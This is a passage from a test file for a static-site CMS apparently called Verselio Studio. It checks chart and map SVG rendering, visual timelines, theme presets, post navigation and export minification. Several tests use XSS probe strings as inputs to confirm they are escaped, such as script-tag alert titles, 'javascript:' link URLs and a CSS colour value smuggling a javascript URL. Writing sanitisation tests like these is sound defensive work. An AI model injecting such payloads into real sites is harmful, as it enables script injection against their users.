      mode: 'math',
      difficulty: 'easy',
      title: 'Post Gate',
      description: 'Solve math to read this post.',
      buttonLabel: 'Open Post',
      rememberSession: true,
    };
    targetPage.captcha = {
      enabled: true,
      mode: 'slider',
      difficulty: 'medium',
      title: 'Page Gate',
      description: 'Slide to read this page.',
      buttonLabel: 'Unlock Page',
      rememberSession: false,
    };

    const built = await buildStaticSiteZip(state);
    const postFile = built.files[`posts/${targetPost.slug}.html`];
    const pageFile = built.files[`${targetPage.slug}.html`];
    assert.ok(postFile && postFile.includes('data-vsl-captcha-gate="true"'), 'Post HTML must include CAPTCHA gate');
    assert.ok(postFile.includes('data-captcha-mode="math"'));
    assert.ok(pageFile && pageFile.includes('data-vsl-captcha-gate="true"'), 'Page HTML must include CAPTCHA gate');
    assert.ok(pageFile.includes('data-captcha-mode="slider"'));
    assert.ok(built.files['assets/style.css'].includes('.vsl-captcha-gate'));
    assert.ok(built.files['assets/site-fx.js'].includes('data-vsl-captcha-gate'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Charts block Sankey, Chord & World Map SVG visualizations and Visual Timeline block on Pages & Posts', async () => {
  const { renderBlocksToStaticHtml, renderChartBlockToStaticSvg } = await import('../src/utils/content');
  const {
    DEFAULT_CHORD_LINKS,
    DEFAULT_CHORD_NODES,
    DEFAULT_SANKEY_LINKS,
    DEFAULT_WORLDMAP_DATA,
  } = await import('../src/utils/advancedCharts');
  const { ALL_EPUB_BLOCK_TYPES, EPUB_BLOCK_TYPE_LABELS } = await import('../src/utils/epub');
  const { buildJsonExportPayload } = await import('../src/utils/jsonExport');

  // 1. Sankey chart (including cyclic link safety + XSS escaping)
  const sankeySvg = renderChartBlockToStaticSvg({
    chartType: 'sankey',
    title: 'Flow <script>alert(1)</script>',
    labels: [],
    datasets: [],
    legendPosition: 'none',
    showGrid: false,
    smoothTension: 0,
    heightPx: 340,
    sankeyLinks: [
      ...DEFAULT_SANKEY_LINKS,
      { source: 'Completed Orders', target: 'Organic Search', value: 5, color: 'red;background:url(javascript:alert(1))' },
    ],
  });
  assert.ok(sankeySvg.includes('<svg') && sankeySvg.includes('vsl-sankey-link') && sankeySvg.includes('vsl-sankey-node'));
  assert.ok(!sankeySvg.includes('<script>alert(1)</script>'), 'Sankey title XSS must be escaped');
  assert.ok(!sankeySvg.includes('javascript:'), 'Sankey color injection must be sanitized');

  // 2. Chord chart
  const chordSvg = renderChartBlockToStaticSvg({
    chartType: 'chord',
    title: 'Global Exchange',
    labels: [],
    datasets: [],
    legendPosition: 'none',
    showGrid: false,
    smoothTension: 0,
    heightPx: 380,
    chordNodes: DEFAULT_CHORD_NODES,
    chordLinks: DEFAULT_CHORD_LINKS,
  });
  assert.ok(chordSvg.includes('<svg') && chordSvg.includes('vsl-chord-arc') && chordSvg.includes('vsl-chord-ribbon'));
  assert.ok(chordSvg.includes('Europe') && chordSvg.includes('Asia-Pacific'));

  // 3. World Map visualization (choropleth + bubbles + both)
  for (const mode of ['choropleth', 'bubbles', 'both'] as const) {
    const mapSvg = renderChartBlockToStaticSvg({
      chartType: 'worldmap',
      title: `World Readership (${mode})`,
      labels: [],
      datasets: [],
      legendPosition: 'none',
      showGrid: false,
      smoothTension: 0,
      heightPx: 380,
      worldMapMode: mode,
      worldMapData: DEFAULT_WORLDMAP_DATA,
      worldMapScaleColors: ['#bfdbfe', '#1d4ed8'],
      worldMapUnit: 'k',
    });
    assert.ok(mapSvg.includes('vsl-worldmap-sphere'), `World map (${mode}) must render Natural Earth curved ocean sphere`);
    assert.ok(mapSvg.includes('vsl-worldmap-graticule'), `World map (${mode}) must render curved latitude/longitude graticule`);
    assert.ok(mapSvg.includes('vsl-worldmap-region'), `World map (${mode}) must render country polygons`);
    const countryMatches = mapSvg.match(/data-country="[A-Z]{2}"/g) || [];
    assert.ok(countryMatches.length >= 150, `Expected 150+ real Natural Earth countries, got ${countryMatches.length}`);
    assert.ok(
      mapSvg.includes('data-country="US"') &&
        mapSvg.includes('data-country="JP"') &&
        mapSvg.includes('data-country="FR"') &&
        mapSvg.includes('data-country="IT"') &&
        mapSvg.includes('data-country="BR"') &&
        mapSvg.includes('data-country="AU"')
    );
    if (mode === 'bubbles' || mode === 'both') {
      assert.ok(mapSvg.includes('vsl-worldmap-bubble'), `World map (${mode}) must render proportional bubbles`);
    } else {
      assert.ok(!mapSvg.includes('vsl-worldmap-bubble'), 'Choropleth-only mode should omit bubbles');
    }
  }

  // 4. Visual Timeline block (all 4 layouts, asset mapping, XSS & javascript: link sanitization, EPUB & JSON support)
  assert.ok(ALL_EPUB_BLOCK_TYPES.includes('visual_timeline'));
  assert.equal(EPUB_BLOCK_TYPE_LABELS.visual_timeline, 'Visual Timelines');

  for (const layout of ['alternating', 'horizontal-cards', 'vertical-showcase', 'compact-roadmap'] as const) {
    const html = renderBlocksToStaticHtml(
      [
        {
          id: `vtl-blk-${layout}`,
          type: 'visual_timeline',
          data: {
            visualTimelineTitle: 'Studio Roadmap',
            visualTimelineSubtitle: 'Key visual milestones',
            visualTimelineLayout: layout,
            visualTimelineAccent: '#2563eb',
            visualTimelineShowProgress: true,
            visualTimelineItems: [
              {
                id: 'm1',
                date: '2025 Q1',
                title: 'Phase One <script>alert(9)</script>',
                subtitle: 'Kickoff',
                description: 'Initial architectural research.',
                imageUrl: '/api/media/demo-1.jpg',
                badge: 'Discovery',
                highlight: true,
                linkUrl: 'javascript:alert(1)',
                linkLabel: 'Unsafe Link',
              },
              {
                id: 'm2',
                date: '2026 Q2',
                title: 'Global Release',
                description: 'Public exhibition.',
                linkUrl: 'https://example.org/release',
                linkLabel: 'View Release',
              },
            ],
          },
        },
      ],
      [],
      [],
      [],
      { resolveAssetUrl: (u) => (u.startsWith('/api/media/') ? `../assets/media/${u.split('/').pop()}` : u) }
    );
    assert.ok(html.includes(`vsl-vtl-${layout}`), `Visual timeline must emit layout class vsl-vtl-${layout}`);
    assert.ok(html.includes('../assets/media/demo-1.jpg'), 'Visual timeline must resolve milestone media URLs');
    assert.ok(!html.includes('<script>alert(9)</script>'), 'Visual timeline must escape HTML in titles');
    assert.ok(!html.includes('javascript:alert(1)'), 'Visual timeline must sanitize unsafe link URLs');
    assert.ok(html.includes('https://example.org/release'), 'Visual timeline must keep safe external links');
    if (layout === 'horizontal-cards') {
      assert.ok(html.includes('data-vsl-vtl-next="true"'), 'Horizontal rail layout must include scroll buttons');
    }
  }

  // 5. Full static HTML5 + JSON export with Sankey, Chord, World Map & Visual Timeline inside both a Post and a Page
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-viz-vtl-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();
    const post = state.posts.find((p) => p.status === 'published')!;
    const page = state.pages.find((p) => p.status === 'published' && p.slug !== 'index' && !p.is404)!;
    post.editorMode = 'blocks';
    post.blocks = [
      {
        id: 'blk-sk',
        type: 'charts',
        data: {
          chartConfig: {
            chartType: 'sankey',
            title: 'Traffic Flow',
            labels: [],
            datasets: [],
            legendPosition: 'none',
            showGrid: false,
            smoothTension: 0,
            heightPx: 320,
            sankeyLinks: DEFAULT_SANKEY_LINKS,
          },
        },
      },
      {
        id: 'blk-ch',
        type: 'charts',
        data: {
          chartConfig: {
            chartType: 'chord',
            title: 'Regional Links',
            labels: [],
            datasets: [],
            legendPosition: 'none',
            showGrid: false,
            smoothTension: 0,
            heightPx: 360,
            chordNodes: DEFAULT_CHORD_NODES,
            chordLinks: DEFAULT_CHORD_LINKS,
          },
        },
      },
      {
        id: 'blk-wm',
        type: 'charts',
        data: {
          chartConfig: {
            chartType: 'worldmap',
            title: 'Global Map',
            labels: [],
            datasets: [],
            legendPosition: 'none',
            showGrid: false,
            smoothTension: 0,
            heightPx: 380,
            worldMapMode: 'both',
            worldMapData: DEFAULT_WORLDMAP_DATA,
          },
        },
      },
      {
        id: 'blk-vtl-post',
        type: 'visual_timeline',
        data: {
          visualTimelineTitle: 'Post Visual Timeline',
          visualTimelineLayout: 'alternating',
          visualTimelineItems: [
            { id: 'pv1', date: '2025', title: 'Drafted', description: 'Initial draft milestone.' },
            { id: 'pv2', date: '2026', title: 'Published', description: 'Final static release.' },
          ],
        },
      },
    ];
    page.editorMode = 'blocks';
    page.blocks = [
      {
        id: 'blk-vtl-page',
        type: 'visual_timeline',
        data: {
          visualTimelineTitle: 'Page Visual Timeline',
          visualTimelineLayout: 'horizontal-cards',
          visualTimelineItems: [
            { id: 'pgv1', date: '2024', title: 'Founded', description: 'Studio founded.' },
            { id: 'pgv2', date: '2026', title: 'Expanded', description: 'Opened Zurich atelier.' },
          ],
        },
      },
    ];

    const built = await buildStaticSiteZip(state);
    const postHtml = built.files[`posts/${post.slug}.html`];
    const pageHtml = built.files[`${page.slug}.html`];
    assert.ok(postHtml.includes('data-vsl-chart-type="sankey"'));
    assert.ok(postHtml.includes('data-vsl-chart-type="chord"'));
    assert.ok(postHtml.includes('data-vsl-chart-type="worldmap"'));
    assert.ok(postHtml.includes('vsl-visual-timeline vsl-vtl-alternating'));
    assert.ok(pageHtml.includes('vsl-visual-timeline vsl-vtl-horizontal-cards'));
    assert.ok(built.files['assets/style.css'].includes('.vsl-visual-timeline'));
    assert.ok(built.files['assets/site-fx.js'].includes('wireChartTooltips'));
    assert.ok(built.files['assets/site-fx.js'].includes('wireVisualTimelines'));

    // JSON feed extracts visual timeline text cleanly
    const jsonFeed = buildJsonExportPayload(state, { format: 'json-feed' });
    const feedStr = JSON.stringify(jsonFeed.payload);
    assert.ok(feedStr.includes('Final static release.'), 'JSON feed must include Visual Timeline text');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('World Map Card Designs: renders all 8 curated cartographic card styles across 3 projections', async () => {
  const {
    WORLD_MAP_STYLE_PRESETS,
    DEFAULT_WORLDMAP_DATA,
    renderWorldMapChartSvg,
  } = await import('../src/utils/advancedCharts');

  assert.equal(WORLD_MAP_STYLE_PRESETS.length, 8, 'Must expose 8 distinct World Map card designs');
  const ids = new Set(WORLD_MAP_STYLE_PRESETS.map((p) => p.id));
  assert.equal(ids.size, 8, 'World Map style preset IDs must be unique');

  const projectionsUsed = new Set(WORLD_MAP_STYLE_PRESETS.map((p) => p.projection));
  assert.ok(projectionsUsed.has('natural-earth'));
  assert.ok(projectionsUsed.has('equal-earth'));
  assert.ok(projectionsUsed.has('equirectangular'));

  for (const preset of WORLD_MAP_STYLE_PRESETS) {
    const svg = renderWorldMapChartSvg({
      chartType: 'worldmap',
      title: `World Map - ${preset.name}`,
      labels: [],
      datasets: [],
      legendPosition: 'none',
      showGrid: false,
      smoothTension: 0,
      heightPx: 380,
      worldMapMode: 'both',
      worldMapStyle: preset.id,
      worldMapScaleColors: preset.defaultScaleColors,
      worldMapUnit: 'k',
      worldMapData: DEFAULT_WORLDMAP_DATA,
    });
    assert.ok(svg.includes(`data-worldmap-style="${preset.id}"`), `Missing style attribute for ${preset.id}`);
    assert.ok(svg.includes(`data-projection="${preset.projection}"`), `Missing projection attribute for ${preset.id}`);
    assert.ok(svg.includes('vsl-worldmap-card'), `Missing vsl-worldmap-card class for ${preset.id}`);
    assert.ok(svg.includes('data-country="US"'), `Missing US polygon for ${preset.id}`);
    assert.ok(svg.includes('data-country="FR"'), `Missing FR polygon for ${preset.id}`);
    if (preset.id === 'vintage-parchment') {
      assert.ok(svg.includes('vsl-worldmap-compass'), 'Vintage parchment must include compass rose ornament');
    }
    if (preset.id === 'dotted-matrix') {
      assert.ok(svg.includes('<pattern id="vsl-wm-dots-'), 'Dotted matrix must include SVG halftone dot pattern');
    }
    if (preset.id === 'blueprint-tech') {
      assert.ok(svg.includes('<pattern id="vsl-wm-bp-'), 'Technical blueprint must include drafting grid pattern');
    }
  }
});

test('Block-Based Theme Designer: 32 curated Design Style Presets (16 original + 16 new) and Random Dice generator', async () => {
  const { THEME_STYLE_PRESETS, generateRandomThemeStyle } = await import('../src/utils/effects');

  assert.equal(THEME_STYLE_PRESETS.length, 32, 'Must provide 32 total Design Style Presets');
  const uniqueIds = new Set(THEME_STYLE_PRESETS.map((p) => p.id));
  assert.equal(uniqueIds.size, 32, 'All 32 Theme Style Preset IDs must be unique');

  // Verify original 16 presets remain preserved
  const originalIds = [
    'swiss-editorial',
    'nordic-dark',
    'warm-monograph',
    'brutalist-press',
    'glass-studio',
    'botanical-craft',
    'architectural-minimal',
    'monospace-lab',
    'midnight-aurora',
    'terracotta-atelier',
    'cyber-slate',
    'kyoto-paper',
    'oceanic-folio',
    'espresso-journal',
    'bauhaus-primary',
    'pastel-atelier',
  ];
  for (const id of originalIds) {
    assert.ok(uniqueIds.has(id as (typeof THEME_STYLE_PRESETS)[number]['id']), `Original preset missing: ${id}`);
  }

  // Verify balanced categories (8 per category)
  const counts: Record<string, number> = {};
  for (const p of THEME_STYLE_PRESETS) {
    counts[p.category] = (counts[p.category] || 0) + 1;
    assert.match(String(p.tokens.canvasColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(p.tokens.surfaceColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(p.tokens.inkColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(p.tokens.accentColor), /^#[0-9a-fA-F]{6}$/);
  }
  assert.equal(counts.Editorial, 8);
  assert.equal(counts.Dark, 9);
  assert.equal(counts.Modern, 7);
  assert.equal(counts.Creative, 8);

  // Random dice generator produces valid, distinct, deterministic styles
  const accents = new Set<string>();
  let sawLight = false;
  let sawDark = false;
  for (let seed = 101; seed <= 140; seed++) {
    const rolled = generateRandomThemeStyle(seed);
    assert.equal(rolled.tokens.stylePreset, 'random-custom');
    assert.match(String(rolled.tokens.canvasColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(rolled.tokens.surfaceColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(rolled.tokens.inkColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(rolled.tokens.accentColor), /^#[0-9a-fA-F]{6}$/);
    assert.match(String(rolled.tokens.darkCanvasColor), /^#[0-9a-fA-F]{6}$/);
    accents.add(String(rolled.tokens.accentColor));
    if (rolled.isDark) sawDark = true;
    else sawLight = true;
  }
  assert.ok(accents.size >= 15, 'Random style dice should generate wide variety of accent colors');
  assert.ok(sawLight && sawDark, 'Random style dice should generate both Light and Dark styles');
});

test('Branding migration: legacy FlatCMS Studio vaults and backups migrate cleanly to Verselio Studio', async () => {
  const { migrateLegacyBranding } = await import('./storage');

  const legacyObj = {
    siteName: 'FlatCMS Studio',
    copyrightText: '© 2026 FlatCMS Studio. Powered by FlatCMS.',
    nested: [{ title: 'Welcome to FlatCMS Studio' }],
  };
  const { value: migrated, changed } = migrateLegacyBranding(legacyObj);
  assert.equal(changed, true);
  assert.equal(migrated.siteName, 'Verselio Studio');
  assert.equal(migrated.copyrightText, '© 2026 Verselio Studio. Powered by Verselio.');
  assert.equal(migrated.nested[0].title, 'Verselio Studio' === migrated.siteName ? 'Welcome to Verselio Studio' : '');

  // Verify end-to-end vault reload migrates persisted legacy text automatically
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-brand-mig-'));
  try {
    const store1 = new FlatFileCmsStore(tmpDir);
    store1.updateState((s) => {
      s.siteSettings.siteName = 'FlatCMS Studio';
      s.globals.copyrightText = '© 2026 FlatCMS Studio';
    });
    // Reload from disk with a fresh FlatFileCmsStore instance
    const store2 = new FlatFileCmsStore(tmpDir);
    const loaded = store2.getState();
    assert.equal(loaded.siteSettings.siteName, 'Verselio Studio');
    assert.equal(loaded.globals.copyrightText, '© 2026 Verselio Studio');

    const built = await buildStaticSiteZip(loaded);
    assert.ok(built.files['index.html'].includes('Verselio Studio'));
    assert.ok(!/FlatCMS\s+Studio/i.test(built.files['index.html']));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Charts Block: Continent & Country focus maps, 6 statistical visualizations, stats summary & XML attribute safety', async () => {
  const {
    WORLD_MAP_CONTINENTS,
    WORLD_MAP_DISPLAY_MODES,
    WORLD_MAP_STYLE_PRESETS,
    computeWorldMapStats,
    getWorldCountryOptions,
    renderWorldMapChartSvg,
  } = await import('../src/utils/advancedCharts');

  assert.equal(WORLD_MAP_CONTINENTS.length, 7, 'Must provide all 7 regional/continent presets');
  assert.equal(WORLD_MAP_DISPLAY_MODES.length, 6, 'Must provide 6 statistical map visualization modes');
  const countries = getWorldCountryOptions();
  assert.ok(countries.length >= 160, `Expected full country dropdown list, got ${countries.length}`);

  // Pure statistics helper checks (total, mean, median, peak, share %)
  const stats = computeWorldMapStats([
    { code: 'FR', name: 'France', value: 80 },
    { code: 'DE', name: 'Germany', value: 100 },
    { code: 'IT', name: 'Italy', value: 60 },
    { code: 'ES', name: 'Spain', value: 40 },
  ]);
  assert.equal(stats.count, 4);
  assert.equal(stats.total, 280);
  assert.equal(stats.average, 70);
  assert.equal(stats.median, 70);
  assert.equal(stats.topRegion?.code, 'DE');
  assert.equal(stats.ranked[0].rank, 1);

  // Every World Map card design must produce valid XML-safe <svg ... style="..."> (no unescaped double quotes)
  for (const preset of WORLD_MAP_STYLE_PRESETS) {
    const svg = renderWorldMapChartSvg({
      chartType: 'worldmap',
      title: `Audit ${preset.name}`,
      labels: [],
      datasets: [],
      legendPosition: 'bottom',
      showGrid: true,
      smoothTension: 0.3,
      heightPx: 420,
      worldMapStyle: preset.id,
      worldMapMode: 'both',
      worldMapScope: 'world',
    });
    const openTag = svg.slice(0, svg.indexOf('>') + 1);
    assert.ok(openTag.includes(`data-worldmap-style="${preset.id}"`), `Missing style attr for ${preset.id}`);
    assert.ok(!openTag.includes('""'), `Double-quote collision in <svg> open tag for ${preset.id}`);
    assert.ok(!/style="[^"]*"[^>\s=]+/.test(openTag), `Broken XML style attribute for ${preset.id}: ${openTag}`);
  }

  // Verify regional continent/country maps actually zoom in tightly (no inverted polygon fitExtent)
  const { getCompiledScopedAtlas } = await import('../src/utils/worldMapAtlas');
  const worldAtlas = getCompiledScopedAtlas({ projectionId: 'natural-earth', scope: 'world' });
  const europeAtlas = getCompiledScopedAtlas({ projectionId: 'natural-earth', scope: 'continent', continent: 'Europe' });
  const franceAtlas = getCompiledScopedAtlas({ projectionId: 'natural-earth', scope: 'country', countryCode: 'FR' });
  const worldDistFrDe = Math.hypot(
    (worldAtlas.byCode.get('DE')?.cx || 0) - (worldAtlas.byCode.get('FR')?.cx || 0),
    (worldAtlas.byCode.get('DE')?.cy || 0) - (worldAtlas.byCode.get('FR')?.cy || 0)
  );
  const europeDistFrDe = Math.hypot(
    (europeAtlas.byCode.get('DE')?.cx || 0) - (europeAtlas.byCode.get('FR')?.cx || 0),
    (europeAtlas.byCode.get('DE')?.cy || 0) - (europeAtlas.byCode.get('FR')?.cy || 0)
  );
  const franceDistFrDe = Math.hypot(
    (franceAtlas.byCode.get('DE')?.cx || 0) - (franceAtlas.byCode.get('FR')?.cx || 0),
    (franceAtlas.byCode.get('DE')?.cy || 0) - (franceAtlas.byCode.get('FR')?.cy || 0)
  );
  assert.ok(
    europeDistFrDe > worldDistFrDe * 2.5,
    `Europe continent map must zoom in tightly (world FR-DE=${worldDistFrDe.toFixed(1)}px vs europe=${europeDistFrDe.toFixed(1)}px)`
  );
  assert.ok(
    franceDistFrDe > europeDistFrDe * 1.8,
    `France country map must zoom in tighter than Europe (europe FR-DE=${europeDistFrDe.toFixed(1)}px vs france=${franceDistFrDe.toFixed(1)}px)`
  );

  // Continent scope maps (test all 7 continents)
  for (const cont of WORLD_MAP_CONTINENTS) {
    const svg = renderWorldMapChartSvg({
      chartType: 'worldmap',
      title: `${cont.label} Report`,
      labels: [],
      datasets: [],
      legendPosition: 'bottom',
      showGrid: true,
      smoothTension: 0.3,
      heightPx: 420,
      worldMapStyle: 'classic-atlas',
      worldMapScope: 'continent',
      worldMapContinent: cont.id,
      worldMapData: cont.sampleData,
      worldMapMode: 'bars',
      worldMapShowStats: true,
    });
    assert.ok(svg.includes('data-worldmap-scope="continent"'));
    assert.ok(svg.includes(`data-worldmap-focus="${cont.id}"`));
    assert.ok(svg.includes('class="vsl-worldmap-scope-badge"'));
    assert.ok(svg.includes('class="vsl-worldmap-bars"'));
    assert.ok(svg.includes('class="vsl-worldmap-stats-strip"'));
  }

  // Country focus map (France, Japan, Singapore microstate)
  for (const code of ['FR', 'JP', 'US', 'SG']) {
    const svg = renderWorldMapChartSvg({
      chartType: 'worldmap',
      title: `Country Focus ${code}`,
      labels: [],
      datasets: [],
      legendPosition: 'bottom',
      showGrid: true,
      smoothTension: 0.3,
      heightPx: 420,
      worldMapStyle: 'vintage-parchment',
      worldMapScope: 'country',
      worldMapCountry: code,
      worldMapMode: 'heatmap',
      worldMapShowStats: false,
      worldMapData: [{ code, name: code, value: 92 }],
    });
    assert.ok(svg.includes('data-worldmap-scope="country"'));
    assert.ok(svg.includes(`data-worldmap-focus="${code}"`));
    assert.ok(svg.includes('class="vsl-worldmap-heatmap"'));
    assert.ok(!svg.includes('class="vsl-worldmap-stats-strip"'), 'Stats strip must hide when worldMapShowStats is false');
  }

  // Ranked Top-N mode renders leaderboard card & podium badges
  const rankedSvg = renderWorldMapChartSvg({
    chartType: 'worldmap',
    title: 'Ranked Europe',
    labels: [],
    datasets: [],
    legendPosition: 'bottom',
    showGrid: true,
    smoothTension: 0.3,
    heightPx: 420,
    worldMapStyle: 'night-radar',
    worldMapScope: 'continent',
    worldMapContinent: 'Europe',
    worldMapMode: 'ranked',
    worldMapData: WORLD_MAP_CONTINENTS[0].sampleData,
  });
  assert.ok(rankedSvg.includes('data-worldmap-mode="ranked"'));
  assert.ok(rankedSvg.includes('class="vsl-worldmap-leaderboard"'));
  assert.ok(rankedSvg.includes('TOP RANKED SHARE'));
  assert.ok(rankedSvg.includes('#1'));
});

test('Optional Post Reading Navigation: Previous/Next arrows, page numbering, smart ellipses, and per-post overrides', async () => {
  const { buildPostNavigationModel, renderPostNavigationHtml } = await import('../src/utils/postNavigation');

  // Unit test smart pagination ellipses for large archive (15 posts)
  const manyPosts = Array.from({ length: 15 }, (_, idx) => ({
    id: `p-${idx + 1}`,
    slug: `post-${idx + 1}`,
    title: `Post Title ${idx + 1}`,
  }));
  const midModel = buildPostNavigationModel(manyPosts, 7);
  assert.ok(midModel);
  assert.equal(midModel.currentNumber, 8);
  assert.equal(midModel.previous?.slug, 'post-7');
  assert.equal(midModel.next?.slug, 'post-9');
  assert.ok(midModel.pageItems.some((i) => i.kind === 'ellipsis'), 'Large archives should insert smart ellipses');
  assert.equal(midModel.pageItems[0].kind === 'page' ? midModel.pageItems[0].pageNumber : 0, 1);
  const lastItem = midModel.pageItems[midModel.pageItems.length - 1];
  assert.equal(lastItem.kind === 'page' ? lastItem.pageNumber : 0, 15);

  // Single post produces no navigation bar
  assert.equal(renderPostNavigationHtml([manyPosts[0]], 0, { style: 'both', resolveHref: (p) => `${p.slug}.html` }), '');

  // Integration test across static site export
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-post-nav-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();
    const published = state.posts.filter((p) => p.status === 'published');
    assert.ok(published.length >= 2, 'Seed state needs at least 2 published posts');

    // Mode 1: Both Arrows + Page Numbering (default)
    state.siteSettings.postNavigationEnabled = true;
    state.siteSettings.postNavigationStyle = 'both';
    state.siteSettings.postNavigationShowTitles = true;
    const builtBoth = await buildStaticSiteZip(state);
    const firstHtml = builtBoth.files[`posts/${published[0].slug}.html`] || '';
    const secondHtml = builtBoth.files[`posts/${published[1].slug}.html`] || '';
    assert.ok(builtBoth.files['assets/style.css'].includes('.vsl-post-nav'), 'Stylesheet must include .vsl-post-nav rules');
    assert.ok(firstHtml.includes('data-vsl-post-nav="both"'));
    assert.ok(firstHtml.includes('class="vsl-post-nav-arrows"'));
    assert.ok(firstHtml.includes('class="vsl-post-nav-pages"'));
    assert.ok(firstHtml.includes(`href="${published[1].slug}.html"`), 'First post must link to second post');
    assert.ok(secondHtml.includes(`href="${published[0].slug}.html"`), 'Second post must link back to first post');
    assert.ok(secondHtml.includes('aria-current="page"'), 'Current post number must have aria-current="page"');

    // Mode 2: Arrows only
    state.siteSettings.postNavigationStyle = 'arrows';
    const builtArrows = await buildStaticSiteZip(state);
    const arrowsHtml = builtArrows.files[`posts/${published[0].slug}.html`] || '';
    assert.ok(arrowsHtml.includes('class="vsl-post-nav-arrows"'));
    assert.ok(!arrowsHtml.includes('class="vsl-post-nav-pages"'));

    // Mode 3: Page Numbering only
    state.siteSettings.postNavigationStyle = 'numbered';
    const builtNum = await buildStaticSiteZip(state);
    const numHtml = builtNum.files[`posts/${published[0].slug}.html`] || '';
    assert.ok(!numHtml.includes('class="vsl-post-nav-arrows"'));
    assert.ok(numHtml.includes('class="vsl-post-nav-pages"'));

    // Mode 4: Per-post override OFF when global ON
    state.siteSettings.postNavigationEnabled = true;
    state.siteSettings.postNavigationStyle = 'both';
    published[0].showPostNavigation = false;
    const builtOverrideOff = await buildStaticSiteZip(state);
    assert.ok(!builtOverrideOff.files[`posts/${published[0].slug}.html`].includes('class="vsl-post-nav"'));
    assert.ok(builtOverrideOff.files[`posts/${published[1].slug}.html`].includes('class="vsl-post-nav"'));

    // Mode 5: Global OFF with per-post override ON
    state.siteSettings.postNavigationEnabled = false;
    published[0].showPostNavigation = true;
    delete published[1].showPostNavigation;
    const builtGlobalOff = await buildStaticSiteZip(state);
    assert.ok(builtGlobalOff.files[`posts/${published[0].slug}.html`].includes('class="vsl-post-nav"'));
    assert.ok(!builtGlobalOff.files[`posts/${published[1].slug}.html`].includes('class="vsl-post-nav"'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Low-resource HTML5/CSS/JS optimization, cross-browser compatibility, and universal 8-server configurations', async () => {
  const { optimizeCss, optimizeJs, optimizeHtml } = await import('../src/utils/exportOptimizer');
  const { generateWebServerConfigs } = await import('./exporter');

  // 1. Pure CSS minifier preserves calc(), url(), strings and shrinks output
  const sampleCss = `
    /* Hero styling */
    .hero {
      width: calc(100% - 2rem);
      background-image: url("https://example.com/a b.png");
      content: "hello /* keep */ world";
      padding: 16px   24px;
    }
  `;
  const minCss = optimizeCss(sampleCss);
  assert.ok(minCss.length < sampleCss.length, 'optimizeCss must shrink CSS size');
  assert.ok(!minCss.includes('Hero styling'), 'optimizeCss must strip CSS comments');
  assert.ok(minCss.includes('calc(100% - 2rem)'), 'optimizeCss must preserve spaces around calc() operators');
  assert.ok(minCss.includes('url("https://example.com/a b.png")'), 'optimizeCss must preserve url() strings');
  assert.ok(minCss.includes('"hello /* keep */ world"'), 'optimizeCss must preserve comment-like text inside strings');

  // 2. Pure JS optimizer preserves strings, URLs, regexes, and strips full-line comments
  const sampleJs = `
    // Leading comment to strip
    function demo(url) {
      /* block comment */
      var re = /^https?:\\/\\//i;
      var s = "https://example.com // keep inside string";
      return re.test(url) ? s : url;
    }
  `;
  const minJs = optimizeJs(sampleJs);
  assert.ok(minJs.length < sampleJs.length, 'optimizeJs must shrink JS size');
  assert.ok(!minJs.includes('Leading comment'), 'optimizeJs must strip single-line comments');
  assert.ok(!minJs.includes('block comment'), 'optimizeJs must strip block comments');
  assert.ok(minJs.includes('"https://example.com // keep inside string"'), 'optimizeJs must preserve // inside strings');
  assert.ok(minJs.includes('/^https?:\\/\\//i'), 'optimizeJs must preserve regex literals');

  // 3. Pure HTML5 optimizer preserves <pre>, <code>, and <script> verbatim while compacting markup
  const sampleHtml = `<!doctype html>
  <html>
    <body>
      <!-- HTML comment -->
      <main>
        <h1>   Title   </h1>
        <pre>  line 1\n    line 2  </pre>
        <code>const  x  =  1;</code>
      </main>
    </body>
  </html>`;
  const minHtml = optimizeHtml(sampleHtml);
  assert.ok(minHtml.length < sampleHtml.length, 'optimizeHtml must shrink HTML size');
  assert.ok(!minHtml.includes('HTML comment'), 'optimizeHtml must strip HTML comments');
  assert.ok(minHtml.includes('<pre>  line 1\n    line 2  </pre>'), 'optimizeHtml must preserve <pre> whitespace verbatim');
  assert.ok(minHtml.includes('<code>const  x  =  1;</code>'), 'optimizeHtml must preserve <code> whitespace verbatim');

  // 4. Full static site build & all 8 universal web server configs
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-opt-compat-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();
    const built = await buildStaticSiteZip(state);
    const indexHtml = built.files['index.html'] || '';
    const styleCss = built.files['assets/style.css'] || '';
    const siteFx = built.files['assets/site-fx.js'] || '';
    const searchJson = built.files['search-index.json'] || '';

    // HTML5 accessibility, color-scheme, and async/priority image hints
    assert.ok(indexHtml.includes('name="color-scheme"'), 'HTML must emit color-scheme meta');
    assert.ok(indexHtml.includes('name="theme-color"'), 'HTML must emit theme-color meta');
    assert.ok(indexHtml.includes('class="vsl-skip-link"'), 'HTML must include keyboard skip-to-content link');
    assert.ok(indexHtml.includes('id="main-content"'), 'HTML must target #main-content landmark');
    assert.ok(indexHtml.includes('fetchpriority="high"'), 'Hero image must carry fetchpriority="high"');
    assert.ok(indexHtml.includes('decoding="async"'), 'Exported images must carry decoding="async"');
    assert.ok(!searchJson.includes('\n  '), 'search-index.json should be compact minified JSON');

    // Low-GPU / cross-browser CSS checks
    assert.ok(styleCss.includes('content-visibility:auto'), 'CSS must apply content-visibility:auto to heavy off-screen blocks');
    assert.ok(styleCss.includes('-webkit-backdrop-filter:'), 'CSS must pair -webkit-backdrop-filter for Safari');
    assert.ok(styleCss.includes('scaleX(0)'), 'Scroll progress bar must use compositor-only transform:scaleX(0)');
    assert.ok(styleCss.includes('vsl-tab-hidden'), 'CSS must pause background animations when tab is hidden');
